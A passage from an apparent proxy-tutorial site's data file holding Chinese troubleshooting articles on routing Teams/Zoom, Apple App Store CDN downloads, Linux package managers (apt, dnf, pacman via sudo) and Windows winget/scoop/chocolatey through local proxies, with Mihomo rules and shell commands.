        heading: '极其关键的反直觉检查：问清楚客户/公司会议服务器到底是不是本来就在中国直连很快！',
        paragraphs: [
          '这一条坑每天都有大批外企员工或者出海团队中招：**Microsoft Teams (尤其中国世纪互联版或者配置了上海/北京/香港直连亚太媒体节点的外企租户) 以及部分开启了全球智能加速边缘的 Zoom 国际会议室！** 当你的国内同事或者甚至亚太地区节点本身直连官方商业专线延迟只有 25ms 且无比丝滑稳健的时候，你强行开着电脑全局代理把它们全部拖进先去日本/美国节点再绕回新加坡的机场长链里——纯属自找苦吃平白增加两百毫秒绕路！开重要高标会前花 10 秒看一眼会议网络连接面板或试着关半分钟代理比比音质，如果发现直连比走梯子稳得多，直接把对应应用或者国内特定企业域名放进 `DIRECT`！',
        ],
      },
    ],
    troubleshooting: {
      symptom: '我在开 Zoom/Teams 会议期间共享电脑屏幕演示文档的时候，声音突然卡断或者别人反应我这边屏幕冻结好几秒。',
      diagnosis: [
        '优先排查 **两处极高发家用硬件卡脖点**：① **是不是开启了家里没有 QoS 保护的“极窄家庭宽带上行 (`Upload Speed`)”同时还有网盘备份或者 NAS 正在悄悄后台狂传文件！** 家庭宽带物理上传通常仅仅只有 `30–50Mbps`，一旦上行队列被任何其他程序塞爆引起 Bufferbloat（见 TK-157），开会视频屏幕共享上行流延迟直接炸穿 `400ms` 断声音！务必在开重要线上会议时暂停云盘同步或给主路由打开 `SQM CAKE`；',
        '② **确认正在连接的机场节点是否真的支持并开启了流畅不丢包的 `UDP: true` 转发且电脑当时别隔两堵墙连在极弱 2.4GHz Wi-Fi 上**——用网线插直连或切至就近满格 5GHz Wi-Fi 兼核实选用的机场专线 `StDev < 5ms` 立竿见影丝滑！',
      ],
    },
    riskAndRollback: {
      riskNote: '如果在开着重要不可中断的线上客户语音演示会议中途去点击电脑代理软件的“一键全局所有节点重新测延迟”或者不小心切到了 `url-test` 频繁自动跳组配置，切换节点的那一瞬间会造成当前活跃长连接 UDP 端口重新建连闪断，导致会议屏幕当场黑掉跳出“Reconnecting...”极其尴尬！',
      rollbackSteps: [
        '开重要会议前五分钟预先检查并固定锁死在一个已经过实测极稳妥的手动 `select` 专线节点之上，会议中途绝不触发全局测速或订阅更新重载操作！',
        '若会议进行到一半突然遇到所在代理线路突发剧烈波动断声，最敏捷的 3 秒紧急救火方案是切开会议静音、直接切换使用自带相对更稳健直连（或手机 5G 热点直连）立即接续发言而不耽误会议进程。',
      ],
    },
    faqs: [
      {
        q: '“在机场节点的协议里，打跨国会议选 **`Trojan / SS-2022`** 这类走物理 IEPL 专线的节点好，还是用听说抗丢包神勇的 **`Hysteria 2`** 更好呀？”',
        a: '非常精辟的关键取舍！如果你在用一家本身拥有极其稳定不丢包 **IEPL/IPLC 物理专线** 的高质量机场（如榜单排名前列的稳健专线组），**死死首选跑在物理专线上面的原生极低抖动 `SS-2022` / `Trojan`（带 `udp: true`）**——因为专线本来内部丢包几乎就是零且抖动稳在 1–3ms！只有在你被迫连着一条极易产生公网晚高峰丢包、或者你人在信号飞快切换移动的高铁/酒店弱网直连环境中没有靠谱专线可选时，BBR 模式的 `TUIC v5` 或者温和不超标的 `Hysteria 2` 才凭 QUIC 无阻塞与抗丢包连接迁移机制发挥救急奇效（且切记不要虚标超发 Brutal 把窄窄的家宽上行直接冲炸！）。',
      },
      {
        q: '“Teams 或 Slack 桌面端也是 Electron 软件，我在软件里面没有找到填 HTTP 代理的框怎么办？”',
        a: '正因为如此，处理这批含有大量实时动态流媒体语音端口 (`UDP 3478–3481`、`UDP 8801–8810`) 的现代大型协同办公套件时，打开完整且配妥白名单的桌面级 **`TUN` 虚拟网卡模式**（而非仅仅靠应用自己是否听话去读系统的 HTTP 端口）才是能确保声音画面双双平滑接入优质专线的标准正确前提！',
      },
    ],
    references: [
      { label: 'Zoom Official Network Firewall & Bandwidth Guidelines', url: 'https://support.zoom.com/hc/en/article?id=zm_kb&sysparm_article=KB0060548' },
      { label: 'Microsoft Learn: Prepare Organization Network for Microsoft Teams (Media UDP Ports)', url: 'https://learn.microsoft.com/en-us/microsoftteams/prepare-network' },
    ],
    relatedSlugs: [
      'stun-turn-and-ice-leak-in-electron-video-apps',
      'mtr-packet-loss-interpretation-false-vs-real',
      'qos-sqm-cake-bufferbloat-under-proxy-load',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'jilian'],
    diagramId: 'TK-SVG-34',
    updatedAt: '2026-12-10',
  },
  {
    id: 'TK-240',
    slug: 'apple-app-store-slow-download-via-cdn-direct',
    shelf: 'C6',
    title: '外区 Apple ID 下载 App 龟速？将 `iosapps.itunes.apple.com` 与苹果 CDN 从代理剔除直连跑满千兆',
    seoTitle: '外区App Store下载慢分流直连苹果CDN：iosapps.itunes.apple.com规则',
    seoDescription: '彻底解决切换美区/港区/日区Apple ID在App Store买下或更新几个GB的大型游戏和工作软件时慢如蜗牛兼狂耗机场流量包的问题，教你把Apple账户验证与实际应用软件包分发CDN (iosapps/osxapps.itunes.apple.com)精准拆分成代理+直连满速方案。',
    primaryKeyword: '外区App Store下载慢分流直连苹果CDN',
    searchIntent: '日常提速 / Apple CDN',
    lead: '为了用上海外专属软件和最新生态，大家手机和 Mac 上少不了一两个外区 Apple ID。可平时切过去下个微信海外版还行，一遇到下几个 GB 的 Xcode、Final Cut 或者大型手游——哪怕开着最贵的专线机场，下载圈圈硬是像老牛一样一两兆每秒爬得急死人、顺便把月度机场流量狠狠吃掉一块！其实你根本不用全走代理拖下载：苹果早就在中国大陆及近海广泛铺满了满速边缘缓存节点。',
    principleSummary: '苹果生态把 **“账户地区验证/商店页面浏览鉴权”** 和 **“实际应用安装包 `.ipa`/`.pkg` 文件字节流下载”** 严密隔离在不同主机名体系下！当你用外区 Apple ID 打开 App Store 搜索、点购买鉴权或者加载用户主页数据时，请求发向需要海外连通性的核心商店与认证域名；**而一旦鉴权通过点击开始真正往手机/电脑下载几 GB 安装数据包时，下载引擎转而大口拉取位于 **`iosapps.itunes.apple.com`** 与 **`osxapps.itunes.apple.com`** 域名下的苹果全球分发边缘 CDN（结合当地国内/近岸 Akamai/网宿直连加速节点在国内本地往往可以直连拉出几十上百 MB/s 满速带宽且完全零耗代理流量！）**。',
    sections: [
      {
        heading: '理解为什么“外区 ID 下载 App 走直连，不会提示地区错误”',
        paragraphs: [
          '不少新手因为怕切回直连导致美区账号下载报错或者不敢改规则。完全不用瞎担心：App Store 对“你的账号到底有没有购买权、处于哪个国家商店”的校验动作，全部集中在商店列表 API、登录认证及点击「获取 (`Get`)」按钮那一秒发往 `buy.itunes.apple.com` 与 `apps.apple.com` 的控制报文上；',
          '等服务器核实完毕给你吐回一条带着数字签名鉴权 Token 的临时静态文件下载地址时，那个地址落在了纯粹的静态包分发域名 **`iosapps.itunes.apple.com`**（iOS App 下载包）与 **`osxapps.itunes.apple.com`**（macOS 安装程序及软件升级）上面！国内网络本身长久与苹果维持直连分发合作，只要在规则置顶位置将这两类专属静态下载通道指向 **`DIRECT`** 兼从 `fake-ip-filter` 放行拿到你当地宽带最快的同城真实 CDN IP，下载体验瞬间起飞！',
        ],
      },
      {
        heading: 'Mihomo / Shadowrocket 精确剥离苹果包分发 CDN 跑满本地宽带配置模板',
        paragraphs: [
          '请注意分寸把控：不要把全部 `apple.com` 或 `itunes.apple.com` 一刀全部放直连（如果全放直连，那么有时遇上国内网络抽风连不上外区商店搜索页面封面、或者看 Apple TV+ 以及下载 Apple Intelligence 大模型权重反而会出问题！）。仅针对明确承担海量安装包体下载的几个静态分发域做前置直连精调，同时配合苹果服务本地 CDN 规则集最为稳妥干净！',
        ],
        codeBlock: {
          lang: 'yaml',
          title: 'Mihomo 中外区 App Store 浏览走代理 + 大安装包 CDN 跑满千兆直连规则',
          code: `dns:
  fake-ip-filter:
    - 'iosapps.itunes.apple.com'
    - 'osxapps.itunes.apple.com'
    - 'updates-http.cdn-apple.com'

rules:
  # 1. 置顶将大体积安装文件与系统更新分发 CDN 直接走本地宽带直连（零耗费机场流量）：
  - DOMAIN,iosapps.itunes.apple.com,DIRECT
  - DOMAIN,osxapps.itunes.apple.com,DIRECT
  - DOMAIN,updates-http.cdn-apple.com,DIRECT
  - DOMAIN-SUFFIX,mzstatic.com,DIRECT   # 商店高清应用截图及图标静态缓存往往国内直连极快
  # 2. 其余外区 Apple Store 购买认证、账号接口以及如 Apple TV+ 等照常交给代理：
  # - DOMAIN-SUFFIX,itunes.apple.com,PROXY
  # - DOMAIN-SUFFIX,apps.apple.com,PROXY`,
        },
      },
      {
        heading: '万一当地宽带在某一晚对本地 `mzstatic` / 苹果官方直连 CDN 抽风降速怎么办？',
        paragraphs: [
          '现实网络千变万化，绝大多数省市直连 `iosapps.itunes.apple.com` 几乎常年都能轻松飙满 300–1000Mbps；但偶尔如果遇上某地某小众二级宽带在某天夜里对苹果境外部分边缘或者特定系统大更新 (`swcdn.apple.com` 等) 抽风卡死成 50KB/s——不用纠结！只需要把上面对应的那一行从 `DIRECT` 临时切回一个专门的大流量低倍率亚太高速组（比如香港高速节点），或者在 iOS 小火箭客户端里切换成“全局代理”下完那一个特殊文件再切回常规分流即可，主动权全掌握在你自己手里。',
        ],
      },
    ],
    troubleshooting: {
      symptom: '我加好了 `iosapps.itunes.apple.com,DIRECT`，可下载 Xcode 或十几 G 游戏还是扣了我机场里的流量或者依然在龟速走代理？',
      diagnosis: [
        '优先排查 **规则顺序与 `Fake-IP` 污染缓存残留**！第一，打开你的客户端查看上面那几条 `DIRECT` 规则是不是不小心贴在了通用的 `GEOSITE,apple,PROXY` 甚至 `MATCH,PROXY` 的后面（必须放在任何概括苹果的大规则前面最顶部才最先匹配生效！）；',
        '第二，如果此前正在下到一半的时候刚改完规则，或者系统还缓存在之前的 `198.18` Fake-IP 地址池里没有重新查到国内真实 CDN 节点 IP：请在客户端点击“刷新 DNS 缓存”，暂停再重新开始 App Store 下载任务，同时打开客户端「Connections 连接监控」搜一下 `itunes` 确认连接已清晰显示绿标直连 **`DIRECT`**！',
      ],
    },
    riskAndRollback: {
      riskNote: '如果自己不仅日常下普通应用、还需要在系统里抢先更新某些极其冷门甚至存在部分国内区域下架/同步极滞后的最新测试版资源或特殊苹果 AI 资产（例如 Apple Intelligence 某些特定模型资源或极罕见海外区域限定资源，在大陆边缘镜像缓存可能压根没分发或者报错 403/404！），一旦强迫把所有 `apple.com` / `cdn-apple.com` 一刀切死全部置顶直连会造成这部分海外独有资产死活卡在等待进度条下不下来！',
      rollbackSteps: [
        '保持精准只直连明确安全通用的 `iosapps.itunes.apple.com` 与 `osxapps.itunes.apple.com`；遇到下特定系统测试文件/AI 模型反复报不可用错误时，先把客户端临时切往美国节点全局下完即可秒破。',
        '针对普通苹果用户平时国区常用：其实配合社区维护极完善的 **`GEOSITE,apple@cn,DIRECT`** 规则分类（只把确认归属苹果官方中国大陆 CDN 分发节点全部直出，未标注区域或者纯美区特供服务依然留给代理）已经足以兼得千兆速度兼外区完整功能！',
      ],
    },
    faqs: [
      {
        q: '“在电脑上的 Mac App Store 下载 15GB 的 macOS 全新系统安装包或者 Xcode 时，走的是不是就是上面这个 `osxapps` 域名？”',
        a: '基本由 `osxapps.itunes.apple.com`（针对 Mac App Store 下载 `Xcode` 等商店大应用）与 `updates.cdn-apple.com` / `swcdn.apple.com`（针对系统设置的「软件更新」下 `macOS` 系统升级大包）负责承接！把 `swcdn.apple.com`、`updates.cdn-apple.com` 与 `osxapps.itunes.apple.com` 置顶直连放进国内宽带跑，几十 GB 更新一两分钟直接全速飞下来、省下几十块钱机场套餐费！',
      },
      {
        q: '“我能不能直接用 **`GEOSITE,apple-cn,DIRECT`** 或者 `GEOSITE,apple@cn,DIRECT` 代替手写上面这几条独立域？”',
        a: '完全可以！而且更省心全面！在现代 MetaCubeX (`Mihomo`) 与 SagerNet (`sing-box`) 持续保持周更日更的权威规则库里，**`apple@cn`**（或者社区整理好的 `apple-cn` 集合）早就把苹果在国内正常合规部署的所有软件下载缓存、`icloud.com.cn`、甚至地图国内服务等全部打好包了！唯一记得**必须加进 `fake-ip-filter`（如果你开的是 Fake-IP 模式）**兼将其置于任何概括 `apple` 或者 `MATCH` 规则的上方，让苹果系统拿到真正属于你本地宽带的快速直连地址即可。',
      },
    ],
    references: [
      { label: 'Apple Support: Content Caching & Software Update CDN Hostnames', url: 'https://support.apple.com/en-us/101555' },
      { label: 'MetaCubeX Ruleset Repository (apple-cn / @cn attributes)', url: 'https://github.com/MetaCubeX/meta-rules-dat' },
    ],
    relatedSlugs: [
      'apple-apns-push-notifications-direct-rule',
      'steam-and-gaming-client-direct-vs-proxy-split',
      'geoip-and-geosite-database-drift-governance',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'jilian'],
    diagramId: 'TK-SVG-34',
    updatedAt: '2026-12-10',
  },
  {
    id: 'TK-241',
    slug: 'linux-apt-dnf-pacman-clean-proxy-config',
    shelf: 'C6',
    title: 'Ubuntu `apt`、RHEL `dnf` 与 Arch `pacman` 在无 TUN 服务器上临时走本地/局域网代理的标准写法',
    seoTitle: 'Ubuntu apt和Arch pacman设置HTTP代理：sudo -E保留环境变量与dnf配置',
    seoDescription: '解决在无图形界面的Linux服务器或轻量容器内执行sudo apt update、dnf install或pacman -S时环境变量忽然神秘失效的问题，揭示sudo出于安全清理环境变量的env_reset机制，提供sudo -E用法兼/etc/apt/apt.conf.d临时清理配置。',
    primaryKeyword: 'Ubuntu apt和Arch pacman设置HTTP代理',
    searchIntent: 'Linux 运维 / 包管理',
    lead: '登录一台纯命令行的 Ubuntu / Debian 或 Arch Linux 无图形服务器装环境（例如装官方 Docker 源或者更新国外第三方 PGP 源软件），你老老实实在终端里面先敲好了 `export https_proxy=http://127.0.0.1:7890` 兼确认 `curl` 已经跑通，满心欢喜紧接着执行 **`sudo apt update`**——结果它竟然当场硬生生无视你刚设好的代理变量、直接顶着物理直连疯狂超时报错！难道 `apt` 和 `pacman` 天生对代理免疫吗？',
    principleSummary: '元凶压根不是 `apt` 或 `pacman` 自己傲娇，而是你敲在最前面那四个字母 **`sudo`**！出于极度严苛的 Unix 安全提权设计，**`sudo` 默认启用了 `env_reset` 安全清洗机制**：一旦普通用户使用 `sudo` 提权切换成 `root` 执行安装包命令，**为了防恶意环境变量劫持根权限程序，`sudo` 会无情把当前终端用户刚刚 `export` 进去的几乎全部自定义环境变量（包含你的 `HTTP_PROXY`、`HTTPS_PROXY`！）一把抹杀清光再启动后方 `apt`/`pacman`！** 解决之道只有两条：**临时加用 `sudo -E`（或先 `sudo HTTPS_PROXY=... apt update` 在提权后显式传递），或者写进系统包管理器的专属独立配置文件（如 `/etc/apt/apt.conf.d/99proxy` 或 `/etc/dnf/dnf.conf`）！**',
    sections: [
      {
        heading: '理解 `sudo` 的环境变量剥离黑盒兼“一次性干净注入”技巧',
        paragraphs: [
          '当你在终端先运行 `export HTTPS_PROXY="http://127.0.0.1:7890"`，接着直接运行 `sudo pacman -Syu` 或 `sudo apt update`，在跨越 `sudo` 这道提权闸门的瞬间，里面真正干活的 `apt` 进程拿到的根本是一份空空如也的全新净环境！',
          '不想永久改动系统任何配置档案、仅仅想在今天这一次安装某个海外源软件时临时穿一下代理最敏捷零污染的写法只有一句：**把环境变量写在 `sudo` 后面，或者带 `-E`（`--preserve-env`，前提 `/etc/sudoers` 未严苛封死）！** 像 `sudo http_proxy=http://127.0.0.1:7890 https_proxy=http://127.0.0.1:7890 apt update` 这种直接通过命令行透传或者针对不同包管理器提供的单次传参 flag（如 `apt -o Acquire::http::Proxy=...`），命令跑完干干净净不留痕迹！',
        ],
      },
      {
        heading: 'Ubuntu/Debian (`apt`)、RHEL/Fedora (`dnf`) 与 Arch (`pacman`) 临时及持久写法大全',
        paragraphs: [
          '对照你服务器上实际使用的发行版包管理工具，优先推荐使用不留死锁遗患的“单次 CLI 注入写法”；唯有在完全依赖局域网固定长期稳定常驻旁路网关端口的内网隔离测试机器中，才去写入 `/etc/apt/apt.conf.d/proxy.conf` 或 `/etc/dnf/dnf.conf` 并注意及时清退。',
        ],
        codeBlock: {
          lang: 'bash',
          title: 'Linux 三大系包管理器在无 TUN 下安全使用局部/本机代理的标准方法',
          code: `# === 1. Ubuntu / Debian APT (最推荐无污染单次命令注入，不残留永久文件！) ===
sudo apt -o Acquire::http::Proxy="http://127.0.0.1:7890/" \
         -o Acquire::https::Proxy="http://127.0.0.1:7890/" update

# (如需写进持久配置: /etc/apt/apt.conf.d/99proxy 写入 Acquire::http::Proxy "http://...";)

# === 2. Arch Linux Pacman (sudo 默认重置环境，使用 -E 保留或直接 env 传递！) ===
sudo HTTP_PROXY="http://127.0.0.1:7890" HTTPS_PROXY="http://127.0.0.1:7890" pacman -Syu

# === 3. RHEL / Fedora / Rocky DNF ===
# 临时传递 (或直接在 /etc/dnf/dnf.conf 下追加 proxy=http://127.0.0.1:7890)：
sudo HTTPS_PROXY="http://127.0.0.1:7890" dnf makecache`,
        },
      },
      {
        heading: '最容易遗漏的另一半：`apt-key` / `gpg` 导入海外源软件 GPG 公钥密钥环！',
        paragraphs: [
          '在装 Docker、NodeSource 或者 PostgreSQL 官方软件源的时候，除了 `apt update` 拉包清单本身，你往往还得先执行一句 `curl -fsSL https://... | sudo gpg --dearmor` 甚至有时要走传统 `gpg --keyserver keyserver.ubuntu.com --recv-keys` 去 HKP (`11371` 端口) 拉验证签名公钥！记住：`apt -o Acquire...` 只管 `apt` 自己，管不到你管道前面那个 `curl` 和后面那个 `gpg`！所以**执行导入密钥之前别忘了连前面的 `curl` 一并挂上 `-x` 或全局先开好 `HTTP_PROXY`/`HTTPS_PROXY` 环境变量，甚至对于古老直敲 `11371` 端口经常被国内墙的传统 GPG 钥匙服务器，改走基于标准 80/443 HTTPS 端口的 `hkps://keyserver.ubuntu.com` 或者直接用支持 `--keyserver-options http-proxy=http://127.0.0.1:7890` 参数穿过代理拉钥，方能丝滑彻底过关！**',
        ],
      },
    ],
    troubleshooting: {
      symptom: '我在某台终端照着写了 `sudo -E apt update` 却依然提示连接不到源，甚至报错 `sudo: sorry, you are not allowed to preserve the environment`！',
      diagnosis: [
        '优先看提示：不少高安全性企业Linux发行版默配 `/etc/sudoers` 直接禁止普通用户用 `-E` 无差别保留环境变量或者 `env_keep` 里压根不含 `http_proxy`！此时最老实绕开限制的方法是直接用 **`sudo env HTTPS_PROXY="http://127.0.0.1:7890" apt update`**（或者上面代码块中展示的 APT 原生 `-o Acquire::https::Proxy="..."` 选项参数，完全不依靠穿透 sudo 环境变量继承，100% 必生效！）。',
        '另外别忘了最朴素的一句检查：看看你这台 Linux 服务器连着的如果是国内合规高速清华/中科大/阿里云官方 Linux 发行版镜像源 (`mirrors.tuna.tsinghua.edu.cn` 等)，平时根本**不需要去走机场代理拉几十个 GB 的常规发行版系统更新包！** 直接把基础系统镜像源保持直连国内权威合规源，**仅仅只在添加类似 `download.docker.com` 等少数容易连不上的海外官方专项第三方软件仓库时临时指定一次单行代理**（甚至给 `/etc/apt/apt.conf.d/` 设置分域名指定：`Acquire::http::Proxy::download.docker.com "http://127.0.0.1:7890";` 兼其余系统源全部 **`DIRECT`** 直连！），既不狂烧宝贵代理流量又保证更新速度飞起！',
      ],
    },
    riskAndRollback: {
      riskNote: '如果在配置 `/etc/apt/apt.conf.d/99proxy` 或 `/etc/dnf/dnf.conf` 里永久写死了 `proxy=http://192.168.10.2:7890`（指向另一台随时可能会关机的同事笔记本或测试旁路由）且忘了清理，日后哪天那台旁路由一关机，这台服务器就会在关键安全打补丁时全面失明卡死；兼且如果把本国清华/阿里极速系统源全部强制丢进海外代理绕大圈去下几百 MB 系统补丁，慢且废钱！',
      rollbackSteps: [
        '如果此前曾写入过永久配置导致系统更新彻底崩溃报 `Could not resolve proxy` 或连接代理被拒，直接删去或者重命名禁用配置档即可：`sudo rm -f /etc/apt/apt.conf.d/99proxy`（或者从 `/etc/dnf/dnf.conf` 删除对应的 `proxy=` 这一行），立刻回归原生直通！',
        '在生产服务器上推荐善用 **`Acquire::https::Proxy::<特定海外域名>`** 的精确按域名指派语法（如仅限 `download.docker.com` 走代理，其余默认 `DIRECT`），兼顾全自动更新又不拖累国内正规官方镜像站！',
      ],
    },
    faqs: [
      {
        q: '“我看到你的 `apt -o` 例子里给 `http` 和 `https` 都写了代理值 `http://127.0.0.1:7890/`，APT 支持单独对某个具体网站开代理而让其它仓库保持直连吗？”',
        a: '支持的！而且这是 `apt` 极其贴心惊艳的一个高级原生特性！只需在 `/etc/apt/apt.conf.d/99proxy-selective` 里面这么写：**`Acquire::http::Proxy::mirrors.tuna.tsinghua.edu.cn "DIRECT";`**（明确直连指定镜像），或者反过来写 **`Acquire::http::Proxy::download.docker.com "http://127.0.0.1:7890/";`** 兼 **`Acquire::https::Proxy::download.docker.com "http://127.0.0.1:7890/";`**！甚至你根本不用全系统开 TUN，就能让系统常规系统包全速走本地国内高校镜像、同时唯独 Docker/Google/NVIDIA 第三方国外源稳稳走过代理！',
      },
      {
        q: '“我在 Arch Linux 敲 `makepkg` 或者使用 `yay` / `paru` 从 AUR 编译软件时经常需要从 GitHub 下源码，前面加了 `sudo -E` 反而报错不让用 root 跑 `makepkg` 怎么办？”',
        a: '因为 Arch 官方严厉禁止以 `root` 身份跑极其危险的 `makepkg`（所以本来就**千万别加 `sudo`** 跑 AUR 工具！）。在普通用户下运行 `yay` 或 `paru` 编译时，由于没有被 `sudo` 剥夺环境，只要你在当前普通用户终端里直接设好 **`export HTTP_PROXY="http://127.0.0.1:7890"` + `export HTTPS_PROXY="http://127.0.0.1:7890"`**（并且按 TK-215 为 GitHub 配齐精准 Git 代理），`makepkg` 里的 `curl` 和 `git` 会完美无缺自动吃到代理，只有在最后打包完毕它自己内部弹窗询问你输入密码调用 `sudo pacman -U` 本地安装离线包的那一步压根不用联网！',
      },
    ],
    references: [
      { label: 'Ubuntu Server / Debian APT Proxy Configuration Official Docs', url: 'https://ubuntu.com/server/docs/package-management' },
      { label: 'ArchWiki: Proxy Server Settings & sudo Environment Preservation', url: 'https://wiki.archlinux.org/title/Proxy_server' },
    ],
    relatedSlugs: [
      'powershell-and-cmd-proxy-env-persistence-trap',
      'git-https-and-ssh-over-443-proxycommand',
      'docker-daemon-pull-vs-buildkit-container-proxy',
    ],
    relatedBrands: ['huanqiuti', 'shanyue', 'jilian'],
    diagramId: 'TK-SVG-34',
    updatedAt: '2026-12-10',
  },
  {
    id: 'TK-242',
    slug: 'windows-winget-chocolatey-scoop-proxy-setup',
    shelf: 'C6',
    title: 'Windows 包管理器 `winget`、`scoop` 与 `chocolatey` 安装 GitHub 工具超时的代理加速指南',
    seoTitle: 'Windows winget和scoop下载慢走代理：三剑客各自代理机制与命令行写法',
    seoDescription: '解决Windows程序员用winget、scoop或chocolatey命令行装开源开发包(Git/Node/Neovim/Python等)时频繁卡在GitHub Releases拉取超时的难题，清晰理清winget调WinHTTP兼--proxy标志、scoop内置config proxy以及choco配置区别。',
    primaryKeyword: 'Windows winget和scoop下载慢走代理',
    searchIntent: 'Windows 开发 / 包管理',
    lead: '越来越多人摆脱了去百度乱点假冒绿色下载站找软件的噩梦，转而用现代优雅的 Windows 包管理器 **`winget`**、**`scoop`** 和 **`chocolatey`** 一行命令自动化装全套开发工具。偏偏很多时候刚开好系统 HTTP 代理，敲进一句 `scoop install git` 或者 `winget install ...`，终端却在拉取托管在 GitHub Releases 里面的安装压缩包时纹丝不动死等几分钟报超时失败——三家各自归顺的底层 Windows 网络管道居然长得全不一样！',
    principleSummary: '三大 Windows 包管理器在网络架构上各自选了不同的底层引擎：**1. 极客程序员最爱的 `scoop`**：纯 PowerShell 编写并在下载阶段高度依赖内部封装网络调用兼允许通过自带独立指令 **`scoop config proxy 127.0.0.1:7890`**（且支持多线程增强 aria2！）；**2. 微软亲儿子 `winget`**：不仅在商店源阶段读取现代系统层 WinHTTP/WinINet，在部分版本中针对第三方 GitHub 安装包下载器调用的也是内建原配传输栈（官方现代版已支持显式传参 **`winget install ... --proxy http://127.0.0.1:7890`** 兼开启全局 TUN 即可无缝通杀）；**3. 老牌 `chocolatey`**：依赖 NuGet/.NET 运行时及内建 `choco config set proxy`，一旦系统环境与 WinINet 没配合好极其容易撞墙卡死。',
    sections: [
      {
        heading: '一眼分辨各自吃的代理开关，再也不用乱敲没用的环境变量',
        paragraphs: [
          '**`scoop`**（极力推荐作为开发者在 Windows 安装 CLI 工具的首选神器，绿色全装在用户根目录免折腾系统盘权限！）：它完全不依赖你去改全局什么永久环境变量——甚至如果你自己写好一句 **`scoop config proxy 127.0.0.1:7890`**，它能丝滑无比地在需要从 `github.com` 拖文件时精确调用代理（不过切记：用 `scoop` 兼如果额外顺手装了 `aria2` 加速多流，必须确认两者之间不要出现协议兼容毛病；同时如果你不需要代理时也可以随手 `scoop config rm proxy` 一秒解绑恢复原汁原味！）。',
          '**`winget`**（Windows 11 开箱自带官方软件库管家）：在早期历史版本里面，哪怕系统开了普通 HTTP 系统代理，因为 `winget` 底层常常以 **WinHTTP 系统服务层（完全无视桌面个人用户的 IE/WinINet 代理弹窗开关！）** 发起请求，经常闹出“浏览器快得飞起、偏偏 `winget` 一动不动”的抓狂怪事（见 TK-043 Windows 三层代理机制详解！）。而好在现代新版 **Winget 1.7+ 已正式官方加入了 `--proxy` 命令行选项**兼可在本地开着 **`TUN` 虚拟网卡** 的状态下畅通无阻秒连！',
        ],
      },
      {
        heading: '三大 Windows 包管理器加速拉取 GitHub 工具标准实操指令全集',
        paragraphs: [
          '如果你手上平时常开着桌面代理客户端的 **健康 `TUN` 虚拟网卡模式**，其实下面这三大包管理器几乎不用记任何参数通通开箱直连拉满（连带的底层 `aria2` 和 `WinHTTP` 全部一网进 TUN！）；而在不能开 TUN 仅跑标准 `7890` 端口的严谨隔离环境里，严格参照下面对应的命令行指令执行最清晰零错误：',
        ],
        codeBlock: {
          lang: 'powershell',
          title: 'Scoop / Winget / Chocolatey 独立走本地 7890 端口标准命令行设置参考',
          code: `# === 1. Scoop (注意协议只需简明 host:port 格式，且兼容移除回滚)： ===
scoop config proxy 127.0.0.1:7890
scoop update
# (不使用代理或端口更改时随时一条指令轻松移除恢复：scoop config rm proxy)

# === 2. Winget (新版官方原生支持 --proxy 选项，或直接开 TUN 免配即通)： ===
winget install --id Git.Git -e --proxy http://127.0.0.1:7890
# (注意查看 winget --version 版本是否较新；若极老旧版本不含 --proxy，需开启 TUN 或设置 WinHTTP！)

# === 3. Chocolatey (支持读取 env 或者写死内建 config set proxy)： ===
# choco install git -y --proxy=http://127.0.0.1:7890`,
        },
      },
      {
        heading: '警惕 `scoop config aria2-enabled true` 在弱节点下的并发自爆坑！',
        paragraphs: [
          '使用 `scoop` 的玩家几乎必然会顺便安装并激活它内建的 **`aria2`** 插件，借此把普通单线程 GitHub 下载变成 16 线程狂飙！但在国内使用代理加速 `scoop` + `aria2` 经常突然报错 **`Error: Download failed (Aria2 error code 1)`**：一方面部分商业机场节点本身严禁单文件过度高并发打流以免被判恶意爬取限流直接切线；另一方面老版本 `scoop` 调用 `aria2` 传递特殊格式的代理参数或者遭遇部分国内 CDN 跳转不兼容！一旦遇到 `scoop` 开着 `aria2` 总是莫名下载失败报错，运行 **`scoop config aria2-enabled false`** 退回简洁皮实的原生安全下载往往一秒瞬间正常完结。',
        ],
      },
    ],
    troubleshooting: {
      symptom: '我在 `winget` 命令行加上了 `--proxy http://127.0.0.1:7890`（或开着桌面代理），可报错还是显示 `The Windows Package Manager (winget) requires access to msstore / winget source` 并且无法安装软件！',
      diagnosis: [
        '优先排查 **两件事**：① **看清楚你的 `winget` 源里面究竟是在拉官方的 `winget` 开源清单源（GitHub CDN 托管），还是拉取了微软商店 **`msstore`** 闭源包？** 如果系统本身微软商店走到了需要 `UWP Loopback` 豁免限制或者 `WinHTTP` 根本连不上微软国内/国际 CDN，运行 `winget source update` 并明确加用 `--source winget` 跳过极其脆弱的 `msstore`；',
        '② **确保你使用的是较新版官方已适配 `--proxy` 的 App Installer (`winget --version >= v1.7`)**，兼确认是否已按照公司管理员规则或因为管理员身份运行导致权限隔离：最一劳永逸省力的手段，仍然是直接打开系统代理软件 **`TUN` 虚拟网卡**（同时放行 `msftconnecttest` 探测域与本地私有段！），连带着一切极难伺候的 WinHTTP 及系统级安装服务全部透明贯通！',
      ],
    },
    riskAndRollback: {
      riskNote: '不要轻信网上搜索出来“用未知个人脚本一键去修改 `winget source add` 替换成一个来历不明的私人镜像包源仓库”——软件安装包分发源极其容易被恶意夹带私货替换下载链接（把正常的开源软件指向带木马的假包！）；始终只信任官方正统仓库并配合合法可信的官方安装与加密代理通道拉包。',
      rollbackSteps: [
        '如果配置 `scoop config proxy 127.0.0.1:7890` 后哪天关掉了桌面代理软件导致敲任何 `scoop` 更新全盘报错拒绝连接，随时运行 **`scoop config rm proxy`** 即刻清理退回纯直连；若是 `choco` 设过持久代理，运行 `choco config unset proxy` 还原。',
        '若曾经为了迁就极老版 `winget` 去修改过系统的 `netsh winhttp set proxy`（参考 TK-043），在日常开启了 TUN 模式之后务必记得执行管理员指令 **`netsh winhttp reset proxy`** 归零恢复干净状态免得造成 WinHTTP 与软件冲突卡死系统更新！',
      ],
    },
    faqs: [
      {
        q: '“为什么大家做前端后端开发都更推荐优先装一个 `scoop` 兼把工具都塞进去，比 `winget` 还好用吗？”',
